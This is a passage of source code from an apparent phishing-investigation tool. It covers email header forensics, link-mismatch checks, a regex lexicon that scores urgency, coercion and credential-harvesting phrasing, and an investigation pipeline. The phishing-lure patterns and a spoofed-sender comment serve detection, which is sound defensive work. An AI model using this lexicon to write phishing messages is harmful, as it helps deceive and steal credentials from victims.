            mismatch = False
            if anchor_text:
                anchor_url_m = URL_REGEX.search(anchor_text)
                if anchor_url_m:
                    claimed_host = extract_host(anchor_url_m.group(0)) or None
                elif re.fullmatch(r"[A-Za-z0-9.-]+\.[A-Za-z]{2,}(?:/\S*)?", anchor_text):
                    claimed_host = extract_host(anchor_text) or None

                if claimed_host and url_reg:
                    claimed_reg = extract_registered_domain(claimed_host)
                    if claimed_reg and claimed_reg != url_reg:
                        mismatch = True

            pair = (href, anchor_text)
            if pair not in seen_pairs:
                seen_pairs.add(pair)
                links.append(
                    ExtractedLink(
                        url=href,
                        anchor_text=anchor_text,
                        anchor_claimed_host=claimed_host,
                        url_host=url_host,
                        url_registered_domain=url_reg,
                        anchor_href_mismatch=mismatch,
                        source="html_anchor",
                    )
                )

    anchor_display_urls = {
        link.anchor_text.strip().rstrip(".,;:")
        for link in links
        if link.anchor_text and URL_REGEX.fullmatch(link.anchor_text.strip())
    }
    # Scan plaintext body (or HTML text outside <a> tags) for bare URLs
    html_without_anchors = ""
    if html_body:
        soup_bare = BeautifulSoup(html_body, "html.parser")
        for a_tag in soup_bare.find_all("a"):
            a_tag.decompose()
        html_without_anchors = soup_bare.get_text(" ", strip=True)

    combined_text = f"{text_body}\n{html_without_anchors}"
    for m in URL_REGEX.finditer(combined_text):
        url = m.group(0).rstrip(".,;:")
        if url in anchor_display_urls or any(link.url == url for link in links):
            continue
        parsed = urlparse(url)
        if not parsed.hostname:
            continue
        links.append(
            ExtractedLink(
                url=url,
                url_host=parsed.hostname.lower(),
                url_registered_domain=extract_registered_domain(parsed.hostname) or None,
                source="plaintext",
            )
        )

    return links


async def parse_eml_bytes(raw_bytes: bytes, enable_live_dns: bool = True) -> EmailForensicsResult:
    """Parse raw .eml bytes into RFC 5322 forensics, auth state, links, and attachments."""
    with measure_latency_ms() as timer:
        if not raw_bytes or not raw_bytes.strip():
            raise ValueError("Empty .eml payload.")

        msg = BytesParser(policy=policy.default).parsebytes(raw_bytes)
        if not (msg.keys()):
            raise ValueError("Malformed email: no RFC 5322 headers found.")

        from_info = _parse_address_field(msg.get("From"))
        reply_to_info = _parse_address_field(msg.get("Reply-To"))
        return_path_info = _parse_address_field(msg.get("Return-Path"))

        if not from_info.address and not msg.get("Subject") and not msg.get("Received"):
            raise ValueError("Malformed email: missing core RFC 5322 headers (From/Subject/Received).")

        reply_to_mismatch = bool(
            reply_to_info.domain
            and from_info.registered_domain
            and reply_to_info.registered_domain != from_info.registered_domain
        )
        return_path_mismatch = bool(
            return_path_info.domain
            and from_info.registered_domain
            and return_path_info.registered_domain != from_info.registered_domain
        )

        # Display-name spoofing detection:
        # Case 1: Display name embeds a different email domain (e.g. "support@paypal.com" <x@evil.xyz>)
        # Case 2: Display name mentions a known brand whose official domains do not match sender domain
        brands = load_brand_registry()
        display_spoof = False
        spoofed_brand: str | None = None
        if from_info.display_name:
            embedded_email_m = EMAIL_IN_TEXT_REGEX.search(from_info.display_name)
            if embedded_email_m and from_info.registered_domain:
                embedded_reg = extract_registered_domain(embedded_email_m.group(1))
                if embedded_reg and embedded_reg != from_info.registered_domain:
                    display_spoof = True

            detected_brand = detect_brand_in_text(from_info.display_name, brands)
            if detected_brand and from_info.registered_domain:
                brand_entry = next((b for b in brands if b.name == detected_brand), None)
                if brand_entry and from_info.registered_domain not in brand_entry.official_registered_domains:
                    display_spoof = True
                    spoofed_brand = detected_brand

        # Body & Attachments extraction
        text_parts: list[str] = []
        html_parts: list[str] = []
        attachments: list[AttachmentInfo] = []
        out_of_scope_execs: list[str] = []

        if msg.is_multipart():
            for part in msg.walk():
                content_disp = str(part.get_content_disposition() or "").lower()
                filename = part.get_filename()
                ctype = part.get_content_type()
                if filename or content_disp == "attachment":
                    payload = part.get_payload(decode=True) or b""
                    fname = filename or "unnamed_attachment"
                    ext = Path(fname).suffix.lower()
                    is_exec = ext in DANGEROUS_EXECUTABLE_EXTENSIONS
                    if is_exec:
                        out_of_scope_execs.append(fname)
                    attachments.append(
                        AttachmentInfo(
                            filename=fname,
                            content_type=ctype,
                            size_bytes=len(payload),
                            sha256=hashlib.sha256(payload).hexdigest(),
                            is_executable_out_of_scope=is_exec,
                        )
                    )
                elif ctype == "text/plain":
                    try:
                        text_parts.append(part.get_content())
                    except Exception:
                        payload = part.get_payload(decode=True) or b""
                        text_parts.append(payload.decode("utf-8", errors="ignore"))
                elif ctype == "text/html":
                    try:
                        html_parts.append(part.get_content())
                    except Exception:
                        payload = part.get_payload(decode=True) or b""
                        html_parts.append(payload.decode("utf-8", errors="ignore"))
        else:
            ctype = msg.get_content_type()
            try:
                content = msg.get_content()
                body_str = content if isinstance(content, str) else str(content)
            except Exception:
                payload = msg.get_payload(decode=True) or b""
                body_str = payload.decode("utf-8", errors="ignore")
            if ctype == "text/html":
                html_parts.append(body_str)
            else:
                text_parts.append(body_str)

        text_body = "\n".join(text_parts).strip()
        html_body = "\n".join(html_parts).strip()
        if not text_body and html_body:
            text_body = " ".join(BeautifulSoup(html_body, "html.parser").get_text(" ", strip=True).split())

        links = _extract_links_from_bodies(text_body, html_body)

        auth_results_hdrs = [str(v) for v in (msg.get_all("Authentication-Results") or [])]
        received_spf_hdrs = [str(v) for v in (msg.get_all("Received-SPF") or [])]
        has_dkim_sig = bool(msg.get_all("DKIM-Signature"))
        auth_eval = parse_auth_headers(auth_results_hdrs, received_spf_hdrs, has_dkim_sig)
        auth_eval = await enrich_with_dns_records(
            auth_eval,
            sender_domain=from_info.domain,
            enable_live_dns=enable_live_dns,
        )

        forensic_flags: list[str] = []
        if display_spoof:
            forensic_flags.append(
                f"display_name_spoofing({spoofed_brand or 'embedded_domain_mismatch'})"
            )
        if reply_to_mismatch:
            forensic_flags.append(
                f"reply_to_mismatch({from_info.registered_domain} -> {reply_to_info.registered_domain})"
            )
        if return_path_mismatch:
            forensic_flags.append(
                f"return_path_mismatch({from_info.registered_domain} -> {return_path_info.registered_domain})"
            )
        if any(l.anchor_href_mismatch for l in links):
            forensic_flags.append("anchor_text_href_mismatch")
        for anomaly in auth_eval.anomalies:
            forensic_flags.append(anomaly)
        if out_of_scope_execs:
            forensic_flags.append(
                f"out_of_scope_executable_attachment({', '.join(out_of_scope_execs)})"
            )

        hops = _parse_received_hops([str(v) for v in (msg.get_all("Received") or [])])

        return EmailForensicsResult(
            present=True,
            message_id=str(msg.get("Message-ID")) if msg.get("Message-ID") else None,
            subject=str(msg.get("Subject")) if msg.get("Subject") else None,
            date=str(msg.get("Date")) if msg.get("Date") else None,
            from_info=from_info,
            reply_to=reply_to_info,
            return_path=return_path_info,
            reply_to_mismatch=reply_to_mismatch,
            return_path_mismatch=return_path_mismatch,
            display_name_spoofing=display_spoof,
            spoofed_brand_in_display_name=spoofed_brand,
            received_hops=hops,
            auth=auth_eval,
            extracted_links=links,
            attachments=attachments,
            out_of_scope_executable_attachments=out_of_scope_execs,
            text_body=text_body,
            html_body=html_body,
            forensic_flags=forensic_flags,
            latency_ms=timer["ms"],
        )
```

---

## `app/services/nlp_engine.py`

```python
from __future__ import annotations

import math
import re
from pathlib import Path

from app.core.config import get_settings
from app.core.logging import get_logger, measure_latency_ms
from app.schemas.nlp import LinguisticSpan, NLPIntentResult

logger = get_logger(__name__)

# Calibrated multi-vector social-engineering signal lexicon (supports <= 30ms local CPU inference
# and serves as the zero-dependency fallback when ONNX DeBERTa/DistilBERT weights are not mounted).
VECTOR_PATTERNS: dict[str, list[tuple[str, float]]] = {
    "urgency": [
        (r"\bwithin\s+(?:\d+\s+)?(?:hours?|hrs?|minutes?|mins?|24h|48h)\b", 0.42),
        (r"\bimmediate(?:ly)?\s+(?:action|attention|verification|response|update)\b", 0.40),
        (r"\burgent(?:ly)?\b", 0.28),
        (r"\bact\s+now\b", 0.34),
        (r"\bexpires?\s+(?:today|soon|in\s+\d+)\b", 0.35),
        (r"\bfinal\s+(?:warning|notice|reminder)\b", 0.38),
        (r"\btime[- ]sensitive\b", 0.30),
        (r"\brequired\s+immediately\b", 0.35),
    ],
    "coercion": [
        (r"\baccount\s+(?:will\s+be\s+)?(?:suspended|locked|disabled|terminated|restricted|closed)\b", 0.48),
        (r"\bimmediate\s+account\s+suspension\b", 0.50),
        (r"\bunauthorized\s+(?:access|login|sign[- ]?in|activity)\b", 0.36),
        (r"\bsecurity\s+(?:alert|breach|violation|hold)\b", 0.32),
        (r"\bfailure\s+to\s+(?:verify|comply|update)\b", 0.40),
        (r"\bpermanent(?:ly)?\s+(?:deleted|suspended|locked|lost)\b", 0.44),
        (r"\blegal\s+action\b", 0.38),
    ],
    "credential_prompt": [
        (r"\bverify\s+your\s+(?:account|identity|password|credentials|login|email)\b", 0.46),
        (r"\bconfirm\s+your\s+(?:password|identity|account|credentials|pin|otp)\b", 0.46),
        (r"\b(?:re-?enter|update|reset|validate)\s+your\s+(?:password|credentials|login)\b", 0.45),
        (r"\bsign\s+in\s+(?:here|below|now|to\s+continue|to\s+verify)\b", 0.34),
        (r"\bclick\s+(?:here|below|the\s+link)\s+to\s+(?:login|verify|unlock|restore)\b", 0.42),
        (r"\bmfa|2fa|one[- ]time\s+(?:code|password)|security\s+code\b", 0.25),
        (r"\bauthentication\s+required\b", 0.34),
    ],
    "financial_prompt": [
        (r"\b(?:invoice|payment|billing|wire\s+transfer|remittance)\s+(?:overdue|failed|declined|pending|update)\b", 0.42),
        (r"\bupdate\s+(?:your\s+)?(?:payment|billing|credit\s+card|bank)\s+(?:method|details|information)\b", 0.48),
        (r"\btax\s+refund\b", 0.35),
        (r"\bdirect\s+deposit\b", 0.30),
        (r"\bpayroll\b", 0.28),
        (r"\bgift\s+card\b", 0.36),
    ],
}


def _sigmoid(x: float) -> float:
    return 1.0 / (1.0 + math.exp(-x))


class NLPEngine:
    """Transformer (ONNX DeBERTa/DistilBERT) + Calibrated Local Social-Engineering Classifier."""

    def __init__(self) -> None:
        self._onnx_session = None
        self._tokenizer = None
        self._backend_name = "calibrated_local_classifier"
        self._try_load_onnx()

    def _try_load_onnx(self) -> None:
        settings = get_settings()
        if not settings.nlp_onnx_model_path:
            return
        model_path = Path(settings.nlp_onnx_model_path)
        if not model_path.exists():
            logger.warning("Configured NLP ONNX model not found at %s; using calibrated local classifier.", model_path)
            return
        try:
            import onnxruntime as ort  # type: ignore
            from transformers import AutoTokenizer  # type: ignore

            self._onnx_session = ort.InferenceSession(str(model_path), providers=["CPUExecutionProvider"])
            tok_path = settings.nlp_tokenizer_path or str(model_path.parent)
            self._tokenizer = AutoTokenizer.from_pretrained(tok_path, local_files_only=True)
            self._backend_name = "onnx_deberta"
            logger.info("Loaded local ONNX NLP model from %s", model_path)
        except Exception as exc:
            logger.warning("ONNX NLP initialization failed (%s); falling back to calibrated local classifier.", exc)
            self._onnx_session = None
            self._tokenizer = None
            self._backend_name = "calibrated_local_classifier"

    def analyze(self, subject: str | None = None, body_text: str | None = None) -> NLPIntentResult:
        with measure_latency_ms() as timer:
            combined = "\n".join(part.strip() for part in (subject or "", body_text or "") if part and part.strip())
            if not combined:
                return NLPIntentResult(present=False, model_backend=self._backend_name, latency_ms=timer["ms"])

            # Optional ONNX Transformer inference branch
            if self._onnx_session is not None and self._tokenizer is not None:
                try:
                    encoded = self._tokenizer(
                        combined[:2048],
                        truncation=True,
                        max_length=256,
                        return_tensors="np",
                    )
                    inputs = {k: v for k, v in encoded.items() if k in {i.name for i in self._onnx_session.get_inputs()}}
                    logits = self._onnx_session.run(None, inputs)[0][0]
                    probs = [float(_sigmoid(float(v))) for v in logits]
                    # Pad/map if binary or 4-head
                    urgency = probs[0] if len(probs) >= 1 else 0.0
                    coercion = probs[1] if len(probs) >= 2 else urgency
                    cred = probs[2] if len(probs) >= 3 else urgency
                    fin = probs[3] if len(probs) >= 4 else 0.0
                    spans = self._extract_spans(combined)
                    overall = round(min(1.0, 0.30 * urgency + 0.30 * coercion + 0.30 * cred + 0.10 * fin), 3)
                    return NLPIntentResult(
                        present=True,
                        model_backend=self._backend_name,
                        urgency_score=round(urgency, 3),
                        coercion_score=round(coercion, 3),
                        credential_prompt_score=round(cred, 3),
                        financial_prompt_score=round(fin, 3),
                        overall_nlp_risk=overall,
                        intent_label=self._classify_intent_label(urgency, coercion, cred, fin),
                        evidence_spans=spans,
                        latency_ms=timer["ms"],
                    )
                except Exception as exc:
                    logger.warning("ONNX NLP runtime error (%s); using calibrated local fallback.", exc)

            spans = self._extract_spans(combined)
            raw_sums = {"urgency": 0.0, "coercion": 0.0, "credential_prompt": 0.0, "financial_prompt": 0.0}
            for sp in spans:
                raw_sums[sp.category] += sp.weight

            # Calibrated logistic mapping (maps 0 -> ~0.04, 0.45 -> ~0.65, 0.85+ -> ~0.94+)
            urgency = round(_sigmoid((raw_sums["urgency"] - 0.30) * 5.2), 3) if raw_sums["urgency"] > 0 else 0.02
            coercion = round(_sigmoid((raw_sums["coercion"] - 0.30) * 5.2), 3) if raw_sums["coercion"] > 0 else 0.02
            cred = round(_sigmoid((raw_sums["credential_prompt"] - 0.28) * 5.2), 3) if raw_sums["credential_prompt"] > 0 else 0.02
            fin = round(_sigmoid((raw_sums["financial_prompt"] - 0.30) * 5.0), 3) if raw_sums["financial_prompt"] > 0 else 0.02

            # High-water weighted fusion across NLP vectors
            top_vec = max(urgency, coercion, cred, fin)
            weighted = 0.28 * urgency + 0.28 * coercion + 0.32 * cred + 0.12 * fin
            overall = round(min(1.0, 0.55 * top_vec + 0.45 * weighted), 3)

            return NLPIntentResult(
                present=True,
                model_backend=self._backend_name,
                urgency_score=urgency,
                coercion_score=coercion,
                credential_prompt_score=cred,
                financial_prompt_score=fin,
                overall_nlp_risk=overall,
                intent_label=self._classify_intent_label(urgency, coercion, cred, fin),
                evidence_spans=spans,
                latency_ms=timer["ms"],
            )

    @staticmethod
    def _extract_spans(text: str) -> list[LinguisticSpan]:
        spans: list[LinguisticSpan] = []
        seen: set[tuple[str, str]] = set()
        for category, patterns in VECTOR_PATTERNS.items():
            for regex, weight in patterns:
                for match in re.finditer(regex, text, re.IGNORECASE):
                    phrase = " ".join(match.group(0).split())
                    key = (category, phrase.lower())
                    if key not in seen:
                        seen.add(key)
                        spans.append(LinguisticSpan(category=category, phrase=phrase, weight=weight))
        return spans

    @staticmethod
    def _classify_intent_label(urgency: float, coercion: float, cred: float, fin: float) -> str:
        if cred >= 0.60 and (urgency >= 0.55 or coercion >= 0.55):
            return "COERCIVE_CREDENTIAL_HARVESTING"
        if cred >= 0.60:
            return "CREDENTIAL_SOLICITATION"
        if fin >= 0.60:
            return "FINANCIAL_BEC_PROMPT"
        if coercion >= 0.60 or urgency >= 0.65:
            return "SOCIAL_ENGINEERING_COERCION"
        return "BENIGN_INFORMATIONAL"


_nlp_engine: NLPEngine | None = None


def get_nlp_engine() -> NLPEngine:
    global _nlp_engine
    if _nlp_engine is None:
        _nlp_engine = NLPEngine()
    return _nlp_engine
```

---

## `app/services/pipeline.py`

```python
from __future__ import annotations

import asyncio
import base64
import uuid
from datetime import datetime, timezone

from sqlalchemy.ext.asyncio import AsyncSession

from app.core.config import get_settings
from app.core.logging import measure_latency_ms
from app.db.models import InvestigationRecord
from app.schemas.common import AnalystVerdict, JourneyType
from app.schemas.domain import DomainAnalysisResult
from app.schemas.email import EmailForensicsResult
from app.schemas.investigation import InvestigationReport
from app.schemas.nlp import NLPIntentResult
from app.schemas.vision import VisionAnalysisResult
from app.schemas.web import WebSandboxResult
from app.services.domain_analyzer import analyze_domains_and_consistency, detect_brand_in_text
from app.services.email_forensics import parse_eml_bytes
from app.services.nlp_engine import get_nlp_engine
from app.services.slm_story import generate_attack_story
from app.services.threat_fusion import fuse_multimodal_evidence
from app.services.vision_engine import get_vision_engine
from app.services.web_sandbox import run_web_sandbox


def _decode_screenshot_base64(data: str | None) -> bytes | None:
    if not data:
        return None
    raw = data.strip()
    if "," in raw and raw.startswith("data:"):
        raw = raw.split(",", 1)[1]
    try:
        return base64.b64decode(raw, validate=True)
    except Exception as exc:
        raise ValueError("Invalid base64 screenshot payload.") from exc


async def run_investigation_pipeline(
    db: AsyncSession,
    raw_eml_bytes: bytes | None = None,
    target_url: str | None = None,
    html_content: str | None = None,
    screenshot_bytes: bytes | None = None,
    screenshot_base64: str | None = None,
    analyst_notes: str | None = None,
    enable_live_dns: bool = True,
    enable_web_sandbox: bool = True,
    enable_slm: bool = True,
) -> InvestigationReport:
    """Execute LookAlike's multimodal phishing investigation pipeline (Journeys 1, 2, 3)."""
    settings = get_settings()
    if screenshot_bytes is None and screenshot_base64:
        screenshot_bytes = _decode_screenshot_base64(screenshot_base64)

    if not any([raw_eml_bytes, target_url, html_content, screenshot_bytes]):
        raise ValueError("At least one artifact (.eml, target_url, html_content, or screenshot) must be supplied.")

    with measure_latency_ms() as total_timer:
        # Determine Journey type
        has_email = bool(raw_eml_bytes)
        has_web = bool(target_url or html_content or screenshot_bytes)
        if has_email and has_web:
            journey = JourneyType.MULTIMODAL
        elif has_email:
            journey = JourneyType.EMAIL
        else:
            journey = JourneyType.WEBPAGE

        # Step 1: Email Forensics (if .eml provided)
        email_res = EmailForensicsResult(present=False)
        if raw_eml_bytes:
            if len(raw_eml_bytes) > settings.max_eml_bytes:
                raise ValueError(f".eml exceeds maximum allowed size ({settings.max_eml_bytes} bytes).")
            email_res = await parse_eml_bytes(raw_eml_bytes, enable_live_dns=enable_live_dns)
            # If user didn't supply explicit target_url, inspect first suspicious/extracted link
            if not target_url and email_res.extracted_links:
                target_url = email_res.extracted_links[0].url
                journey = JourneyType.MULTIMODAL if has_email else JourneyType.WEBPAGE

        claimed_brand_hint = email_res.spoofed_brand_in_display_name or detect_brand_in_text(
            f"{email_res.from_info.display_name or ''} {email_res.subject or ''}"
        )

        # Step 2: Parallel Feature Extraction (NLP Intent + Sandboxed Web Rendering)
        nlp_engine = get_nlp_engine()

        async def _run_nlp() -> NLPIntentResult:
            if email_res.present:
                return nlp_engine.analyze(subject=email_res.subject, body_text=email_res.text_body)
            return NLPIntentResult(present=False)

        nlp_task = asyncio.create_task(_run_nlp())
        web_task = asyncio.create_task(
            run_web_sandbox(
                target_url=target_url,
                html_content=html_content,
                claimed_brand=claimed_brand_hint,
                enable_live_capture=enable_web_sandbox,
            )
        )
        nlp_res, (web_res, captured_shot) = await asyncio.gather(nlp_task, web_task)

        # If webpage text was captured and no email NLP ran, analyze landing page copy too
        if not nlp_res.present and web_res.page_text_snippet:
            nlp_res = nlp_engine.analyze(subject=web_res.page_title, body_text=web_res.page_text_snippet)

        # Step 3: Domain & Email-to-URL Consistency + Computer Vision (on screenshot)
        effective_screenshot = screenshot_bytes or captured_shot
        if effective_screenshot and len(effective_screenshot) > settings.max_image_bytes:
            raise ValueError(f"Screenshot exceeds maximum allowed size ({settings.max_image_bytes} bytes).")

        domain_res: DomainAnalysisResult = analyze_domains_and_consistency(
            email_result=email_res if email_res.present else None,
            target_url=target_url,
            final_landing_url=web_res.final_url,
        )

        vision_engine = get_vision_engine()
        vision_res: VisionAnalysisResult = vision_engine.analyze(
            image_bytes=effective_screenshot,
            landing_url=web_res.final_url or target_url,
            page_title=web_res.page_title,
            page_text=web_res.page_text_snippet,
            dom_has_crp=web_res.is_credential_requiring_page,
            expected_brand_hint=claimed_brand_hint,
        )

        # Step 4: Cross-Modal Threat Fusion & Scoring
        fusion_res = fuse_multimodal_evidence(
            email_res=email_res,
            domain_res=domain_res,
            nlp_res=nlp_res,
            web_res=web_res,
            vision_res=vision_res,
        )

        # Step 5: Local SLM Attack Story & Evidence Graph
        story_res = await generate_attack_story(
            email_res=email_res,
            domain_res=domain_res,
            nlp_res=nlp_res,
            web_res=web_res,
            vision_res=vision_res,
            fusion=fusion_res,
            enable_slm=enable_slm,
        )

    inv_id = f"INV-{uuid.uuid4().hex[:12].upper()}"
    created_at = datetime.now(timezone.utc)

    sla_ms = (
        settings.email_latency_budget_ms
        if journey == JourneyType.EMAIL
        else (
            settings.vision_latency_budget_ms
            if journey == JourneyType.WEBPAGE
            else settings.total_latency_budget_ms
        )
    )

    report = InvestigationReport(
        investigation_id=inv_id,
        created_at=created_at,
        journey_type=journey,
        verdict=AnalystVerdict.PENDING_TRIAGE,
        analyst_notes=analyst_notes,
        email_forensics=email_res,
        domain_analysis=domain_res,
        nlp_intent=nlp_res,
        web_sandbox=web_res,
        vision_analysis=vision_res,
        threat_fusion=fusion_res,
        attack_story=story_res,
        total_latency_ms=total_timer["ms"],
        within_latency_sla=total_timer["ms"] <= sla_ms,
        latency_breakdown_ms={
            "email_forensics_ms": email_res.latency_ms,
            "domain_analysis_ms": domain_res.latency_ms,
            "nlp_intent_ms": nlp_res.latency_ms,
            "web_sandbox_ms": web_res.latency_ms,
            "vision_analysis_ms": vision_res.latency_ms,
            "attack_story_ms": story_res.latency_ms,
            "total_ms": total_timer["ms"],
        },
    )

    subject_or_target = (
        email_res.subject
        or web_res.final_url
        or target_url
        or "Uploaded Screenshot Artifact"
    )[:500]

    record = InvestigationRecord(
        id=inv_id,
        created_at=created_at,
        updated_at=created_at,
        journey_type=journey.value,
        threat_score=fusion_res.threat_score,
        severity=fusion_res.severity.value,
        primary_classification=fusion_res.primary_classification,
        subject_or_target=subject_or_target,
        verdict=AnalystVerdict.PENDING_TRIAGE.value,
        analyst_notes=analyst_notes,
        total_latency_ms=total_timer["ms"],
        screenshot_id=web_res.screenshot_id,
        annotated_screenshot_id=vision_res.annotated_screenshot_id,
        report_json=report.model_dump_json(),
    )
    db.add(record)
    await db.commit()

    return report
```

---

## `app/services/slm_story.py`

```python
from __future__ import annotations

import json

import httpx

from app.core.config import get_settings
from app.core.logging import get_logger, measure_latency_ms
from app.core.security import SecurityPolicyError, validate_local_slm_url
from app.schemas.domain import DomainAnalysisResult
from app.schemas.email import EmailForensicsResult
from app.schemas.fusion import ThreatFusionResult
from app.schemas.nlp import NLPIntentResult
from app.schemas.story import (
    AttackStoryResult,
    AttackStoryStage,
    EvidenceGraph,
    EvidenceGraphEdge,
    EvidenceGraphNode,
)
from app.schemas.vision import VisionAnalysisResult
from app.schemas.web import WebSandboxResult

logger = get_logger(__name__)


def _build_deterministic_stages_and_graph(
    email_res: EmailForensicsResult,
    domain_res: DomainAnalysisResult,
    nlp_res: NLPIntentResult,
    web_res: WebSandboxResult,
    vision_res: VisionAnalysisResult,
    fusion: ThreatFusionResult,
) -> tuple[list[AttackStoryStage], EvidenceGraph, str, str, list[str]]:
    """Build the 7-stage Attack Story (Appendix A) and Evidence Graph strictly from observed evidence."""
    stages: list[AttackStoryStage] = []
    nodes: list[EvidenceGraphNode] = []
    edges: list[EvidenceGraphEdge] = []

    # Stage 1: Sender Impersonation
    if email_res.present:
        sender_disp = email_res.from_info.display_name or "(No Display Name)"
        sender_addr = email_res.from_info.address or "Unknown"
        s1_sev = "HIGH" if email_res.display_name_spoofing else ("MEDIUM" if email_res.reply_to_mismatch else "CLEAN")
        s1_interp = (
            f"Display-name spoofing targeting '{email_res.spoofed_brand_in_display_name or 'external brand'}' detected."
            if email_res.display_name_spoofing
            else (
                "Reply-To/Return-Path domain mismatch observed."
                if email_res.reply_to_mismatch
                else "Sender header extracted without display-name spoofing indicators."
            )
        )
        stages.append(
            AttackStoryStage(
                stage_number=1,
                stage_name="Sender Impersonation",
                concrete_evidence=f"Display Name: {sender_disp} | Sender: {sender_addr}",
                forensic_interpretation=s1_interp,
                severity=s1_sev,
                observed=True,
            )
        )
        nodes.append(
            EvidenceGraphNode(
                id="sender",
                label=f"{sender_disp} <{sender_addr}>",
                node_type="sender",
                risk_level=s1_sev,
            )
        )
    else:
        stages.append(
            AttackStoryStage(
                stage_number=1,
                stage_name="Sender Impersonation",
                concrete_evidence="No .eml email artifact supplied.",
                forensic_interpretation="Sender identity stage is Undefined for URL/screenshot-only investigation.",
                severity="UNDEFINED",
                observed=False,
            )
        )

    # Stage 2: Header Authentication
    if email_res.present:
        auth = email_res.auth
        auth_ev = f"SPF: {auth.spf.value} | DKIM: {auth.dkim.value} | DMARC: {auth.dmarc.value}"
        any_fail = any(v.value in {"FAIL", "SOFTFAIL"} for v in (auth.spf, auth.dkim, auth.dmarc))
        all_undef = all(v.value == "Undefined" for v in (auth.spf, auth.dkim, auth.dmarc))
        s2_sev = "HIGH" if any_fail else ("UNDEFINED" if all_undef else "CLEAN")
        s2_interp = (
            "Email failed cryptographic sender identity verification."
            if any_fail
            else (
                "Authentication headers absent (Undefined); never treated as affirmative proof of legitimacy."
                if all_undef
                else "Observed authentication checks passed."
            )
        )
        stages.append(
            AttackStoryStage(
                stage_number=2,
                stage_name="Header Authentication",
                concrete_evidence=auth_ev,
                forensic_interpretation=s2_interp,
                severity=s2_sev,
                observed=not all_undef,
            )
        )
        nodes.append(EvidenceGraphNode(id="auth", label=auth_ev, node_type="auth", risk_level=s2_sev))
        if any(n.id == "sender" for n in nodes):
            edges.append(EvidenceGraphEdge(source="sender", target="auth", relation="authenticated_via", suspicious=any_fail))

    # Stage 3: Psychological Coercion
    if nlp_res.present:
        top_phrases = ", ".join(f'"{s.phrase}"' for s in nlp_res.evidence_spans[:3]) or "None"
        s3_sev = "HIGH" if nlp_res.overall_nlp_risk >= 0.65 else ("MEDIUM" if nlp_res.overall_nlp_risk >= 0.40 else "CLEAN")
        stages.append(
            AttackStoryStage(
                stage_number=3,
                stage_name="Psychological Coercion",
                concrete_evidence=(
                    f"NLP Urgency: {nlp_res.urgency_score:.2f} | Coercion: {nlp_res.coercion_score:.2f} | "
                    f"Credential Prompt: {nlp_res.credential_prompt_score:.2f} (Cues: {top_phrases})"
                ),
                forensic_interpretation=(
                    "Artificial urgency and/or coercive threats used to compel immediate credential action."
                    if nlp_res.overall_nlp_risk >= 0.45
                    else "Linguistic content shows low social-engineering coercion."
                ),
                severity=s3_sev,
                observed=True,
            )
        )
        nodes.append(
            EvidenceGraphNode(
                id="message",
                label=f"{nlp_res.intent_label} ({nlp_res.overall_nlp_risk:.2f})",
                node_type="message",
                risk_level=s3_sev,
            )
        )
        if any(n.id == "sender" for n in nodes):
            edges.append(
                EvidenceGraphEdge(
                    source="sender",
                    target="message",
                    relation="delivers_lure",
                    suspicious=nlp_res.overall_nlp_risk >= 0.45,
                )
            )

    # Stage 4: Deceptive Navigation
    primary_link = email_res.extracted_links[0] if email_res.extracted_links else None
    target_url = web_res.initial_url or (primary_link.url if primary_link else None)
    final_url = web_res.final_url or target_url
    if target_url or domain_res.email_url_consistency.evaluated:
        cons = domain_res.email_url_consistency
        if primary_link and primary_link.anchor_href_mismatch:
            nav_ev = f"Display Link: {primary_link.anchor_text} -> Target: {primary_link.url}"
        elif web_res.cross_domain_redirect:
            nav_ev = f"Initial URL: {target_url} -> Final Landing: {final_url}"
        elif target_url:
            nav_ev = f"Target URL: {target_url} (Consistency: {cons.consistency_status})"
        else:
            nav_ev = "No URL extracted."

        nav_bad = (
            cons.consistency_status == "MISMATCH_DETECTED"
            or web_res.cross_domain_redirect
            or domain_res.max_domain_risk_score >= 0.45
        )
        s4_sev = "HIGH" if nav_bad else "CLEAN"
        stages.append(
            AttackStoryStage(
                stage_number=4,
                stage_name="Deceptive Navigation",
                concrete_evidence=nav_ev,
                forensic_interpretation=(
                    "Deceptive link/redirect or lookalike domain divergence detected between claimed identity and target host."
                    if nav_bad
                    else "Navigation path shows no cross-domain redirect or anchor mismatch."
                ),
                severity=s4_sev,
                observed=bool(target_url),
            )
        )
        nodes.append(
            EvidenceGraphNode(
                id="destination",
                label=domain_res.primary_target_domain.registered_domain if domain_res.primary_target_domain else (final_url or "URL"),
                node_type="link",
                risk_level=s4_sev,
            )
        )
        prev_id = "message" if any(n.id == "message" for n in nodes) else ("sender" if any(n.id == "sender" for n in nodes) else None)
        if prev_id:
            edges.append(EvidenceGraphEdge(source=prev_id, target="destination", relation="redirects_to", suspicious=nav_bad))

    # Stage 5: Visual Brand Spoofing
    if vision_res.present and vision_res.vision_backend != "skipped":
        brand_name = vision_res.detected_primary_brand or "None detected"
        landing_reg = web_res.final_registered_domain or (
            domain_res.primary_target_domain.registered_domain if domain_res.primary_target_domain else "Unknown"
        )
        s5_sev = "CRITICAL" if vision_res.brand_domain_mismatch else ("CLEAN" if vision_res.detected_primary_brand else "INFO")
        stages.append(
            AttackStoryStage(
                stage_number=5,
                stage_name="Visual Brand Spoofing",
                concrete_evidence=(
                    f"Vision detected '{brand_name}' logo (Confidence: {vision_res.detected_brand_confidence:.2f}) "
                    f"on domain '{landing_reg}'"
                ),
                forensic_interpretation=(
                    vision_res.brand_domain_mismatch_reason
                    or "Visual brand identity matches domain or no impersonation detected."
                ),
                severity=s5_sev,
                observed=True,
            )
        )
        nodes.append(EvidenceGraphNode(id="brand", label=f"Visual Brand: {brand_name}", node_type="brand", risk_level=s5_sev))
        if any(n.id == "destination" for n in nodes):
            edges.append(
                EvidenceGraphEdge(
                    source="destination",
                    target="brand",
                    relation="renders_brand",
                    suspicious=vision_res.brand_domain_mismatch,
                )
            )
    else:
        stages.append(
            AttackStoryStage(
                stage_number=5,
                stage_name="Visual Brand Spoofing",
                concrete_evidence="Webpage screenshot not captured or supplied.",
                forensic_interpretation="Visual brand inspection is Undefined; absence of screenshot does not imply legitimacy.",
                severity="UNDEFINED",
                observed=False,
            )
        )

    # Stage 6: Credential Harvesting
    if web_res.present and (web_res.forms or web_res.is_credential_requiring_page):
        action_summary = (
            ", ".join(web_res.external_submission_targets)
            if web_res.external_submission_targets
            else (web_res.forms[0].resolved_action_url if web_res.forms else "DOM password input")
        )
        s6_sev = "CRITICAL" if web_res.external_credential_submission else ("MEDIUM" if web_res.is_credential_requiring_page else "CLEAN")
        stages.append(
            AttackStoryStage(
                stage_number=6,
                stage_name="Credential Harvesting",
